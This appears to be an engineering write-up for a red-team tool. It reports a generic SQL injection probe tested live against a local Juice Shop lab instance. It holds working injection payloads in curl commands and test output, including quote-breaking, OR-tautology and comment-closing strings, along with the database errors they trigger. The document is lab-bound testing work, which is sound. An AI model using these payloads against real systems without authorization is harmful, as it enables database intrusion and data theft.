# Generic SQLi probe, live against a real target it was never hand-fitted to (2026-12-25)

## Purpose

`services/red/red/domains/web/sqli_generic.py` discovers a candidate field on whatever page
it is given, instead of knowing one target's field in advance the way every other engine in
this package does (including `sqli_blind.py`, Juice Shop's login field only). This is the
live run that proves it against a real, different SQLi surface: Juice Shop's own product
search (`/rest/products/search?q=...`), which `sqli_blind.py` does not touch at all.

## Found by hand first, before writing any detection code

```
curl "http://127.0.0.1:8080/rest/products/search?q=apple"
  -> 200, {"status":"success","data":[{"id":1,"name":"Apple Juice (1000ml)", ...}]}

curl "http://127.0.0.1:8080/rest/products/search?q=apple'"
  -> 500, title: Error: SQLITE_ERROR: near "'%'": syntax error

curl "http://127.0.0.1:8080/rest/products/search?q=%27))--"   vs   ?q=apple
  -> 34158 bytes (looks like every product)                   vs    1617 bytes
```

Real, unescaped string concatenation (the error names the literal pattern `'%'`, i.e. the
query template is `LIKE '%<q>%'`), confirmed independently of anything this probe does.

## First attempt: replacing the field's value outright -- failed honestly, not patched quietly

The probe's first version replaced the `q` field with a bare payload (`'`, `' OR '1'='1`,
`' OR '1'='2`) instead of appending to the existing value. Run live:

```
q="'"                 -> 200, {"status":"success","data":[]}      (no error -- unlike q="apple'")
q="' OR '1'='1"        -> 200, {"status":"success","data":[]}      (identical to the false case)
q="' OR '1'='2"        -> 200, {"status":"success","data":[]}
```

**Honest result: `sqli_generic.run()` returned `None` here.** A bare `'` does not reproduce
the same broken `'%'%'` the real term + quote does (the query needs *something* before the
quote to break the `LIKE '%...%'` pattern open); this was reported as a real gap, not pushed
through.

## Fix: append the payload to the field's own current value, not a replacement

`_send()` now does `values[field] = values.get(field, "") + payload` -- one rule, applied the
same way to every payload (error, true, false), documented in the module. Re-run live:

```
q="apple'"                  -> 500, SQLITE_ERROR (same as the hand-confirmed curl above)
q="applezzz-sqli-probe-1"   -> 200, {"status":"success","data":[]}   (the error-based control)
q="apple' OR '1'='1"        -> 200, {"status":"success","data":[]}   (not what was hoped)
q="apple' OR '1'='2"        -> 200, {"status":"success","data":[]}   (identical to the "true" case)
```

**The error-based pair now differs (500 + a DB error marker vs. 200, no marker) ->
`BooleanDiffOracle` correctly judges `VERIFIED` on the error signal.** The boolean pair still
does not differ here: appending ` OR '1'='1'` leaves a stray `%'` after it (the template is
`'%` + q + `%'`), which makes the OR's right side a string comparison against `'1%'`, always
false either way -- a different closing shape (e.g. the `'))--` found by hand) would be needed
for the boolean path specifically. This is reported as a real, named limitation in the module
docstring, not hidden: **this target verifies through the error-based path only.**

## Actual test run

```
TRIAD_LAB=1 pytest services/red/tests/test_sqli_generic_lab.py -m lab -v -s
```

```
test_generic_probe_finds_the_real_search_sqli_on_juice_shop PASSED
  sqli_generic verdict=verified title="Generic SQL injection in field 'q' (error-based)"
test_generic_probe_finds_nothing_on_the_static_front_page PASSED
```

The second test is the negative control: Juice Shop's `/` is a static Angular shell with no
server-rendered form and no query string, so discovery correctly finds nothing to test, and
`run()` returns `None` rather than inventing a finding.

## What this does and does not show

- Shows: the probe finds a real, different SQLi surface than `sqli_blind.py` covers, through
  genuine discovery (not a hard-coded field) and the project's own existing oracle
  (`BooleanDiffOracle`), with an honest, reported failure and fix along the way.
- Does not show: that the boolean-based path works against this (or any) live target end to
  end -- only the error-based path has a live positive. The boolean path is still covered by
  unit tests with a mocked target shaped to demonstrate it (`test_sqli_generic.py`), and by the
  module's own documented limitation about payload/query-shape mismatch.
- Does not show: resistance to false positives on a real, large, dynamic site -- only against
  the one static negative control tested here (`/`) and the mocked "identical responses"
  cases in the unit tests.

## Local checks

```
python -m ruff check .                 -> All checks passed!
python scripts/validate_contracts.py   -> 7 schemas checked. Problems: 0
python scripts/pm/generate.py --check  -> PM files are up to date.
pytest -m "unit or contract"           -> see PR description for the exact count
```
